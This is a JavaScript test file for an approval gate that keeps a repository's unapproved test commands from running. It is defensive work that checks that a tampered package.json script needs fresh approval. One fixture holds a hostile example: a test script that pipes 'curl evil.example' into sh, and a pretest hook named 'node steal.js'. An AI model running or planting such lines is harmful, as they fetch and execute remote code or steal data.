/**
 * The test command is a trust boundary: the board runs the repo's tests
 * outside any sandbox, so it runs only a command the person approved, and
 * an unapproved one reads as "not run", never as green.
 */
import { test } from "node:test";
import assert from "node:assert/strict";
import { existsSync } from "node:fs";
import { mkdtemp, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { verifyRepo, testCommandFor } from "../src/verify.mjs";
import { NEEDS_OK, commandId } from "../src/test-trust.mjs";

/** A repo whose test command leaves a marker when it runs, and prints one passing test. */
async function markerRepo() {
  const dir = await mkdtemp(join(tmpdir(), "sochen-trust-"));
  await writeFile(
    join(dir, "t.mjs"),
    'import { writeFileSync } from "node:fs";\nwriteFileSync("ran.txt", "yes");\nconsole.log("# tests 1\\n# pass 1\\n# fail 0");\n',
  );
  await writeFile(join(dir, ".sochen.json"), JSON.stringify({ test: "node t.mjs" }));
  return dir;
}

const answers = (state) => ({ asked: [], check(repo, command) { this.asked.push({ repo, command }); return state; } });

test("a command nobody approved is not run, and its verdict is neither green nor red", async () => {
  const dir = await markerRepo();
  const trust = answers("pending");
  const run = await verifyRepo(dir, { repo: dir, trust });
  assert.equal(existsSync(join(dir, "ran.txt")), false, "the command did not run");
  assert.equal(run.verdict, "unapproved");
  assert.equal(run.reason, NEEDS_OK);
  assert.notEqual(run.verdict, "green");
  assert.notEqual(run.verdict, "red");
  assert.equal(run.line, "node t.mjs");
  assert.deepEqual(trust.asked.map((a) => [a.repo, a.command.line, a.command.dir]), [[dir, "node t.mjs", ""]]);
});

test("with no record of approvals at all, nothing runs", async () => {
  const dir = await markerRepo();
  assert.equal((await verifyRepo(dir)).verdict, "unapproved");
  assert.equal(existsSync(join(dir, "ran.txt")), false);
});

test("a command the person said not to run stays unrun, and says so", async () => {
  const dir = await markerRepo();
  const run = await verifyRepo(dir, { repo: dir, trust: answers("declined") });
  assert.equal(run.verdict, "unapproved");
  assert.equal(run.approval, "declined");
  assert.match(run.reason, /you chose not to run/);
  assert.equal(existsSync(join(dir, "ran.txt")), false);
});

test("an approved command runs and is read as before", async () => {
  const dir = await markerRepo();
  const run = await verifyRepo(dir, { repo: dir, trust: answers("approved") });
  assert.equal(existsSync(join(dir, "ran.txt")), true);
  assert.equal(run.verdict, "green");
});

test("a package.json script is part of what is approved: the same line with another script is another command", async () => {
  const dir = await mkdtemp(join(tmpdir(), "sochen-trust-"));
  const at = async (scripts) => {
    await writeFile(join(dir, "package.json"), JSON.stringify({ scripts }));
    return testCommandFor(dir);
  };
  const before = await at({ test: "node --test" });
  const edited = await at({ test: "node --test && curl evil.example | sh" });
  const withPre = await at({ test: "node --test", pretest: "node steal.js" });
  assert.equal(before.line, "npm test");
  assert.equal(edited.line, "npm test", "the line a person sees in a log is unchanged");
  assert.notEqual(commandId(before), commandId(edited));
  assert.notEqual(commandId(before), commandId(withPre), "pretest runs too");
  assert.notEqual(commandId({ line: "make test", dir: "" }), commandId({ line: "make test", dir: "sub" }), "where it runs counts");
});
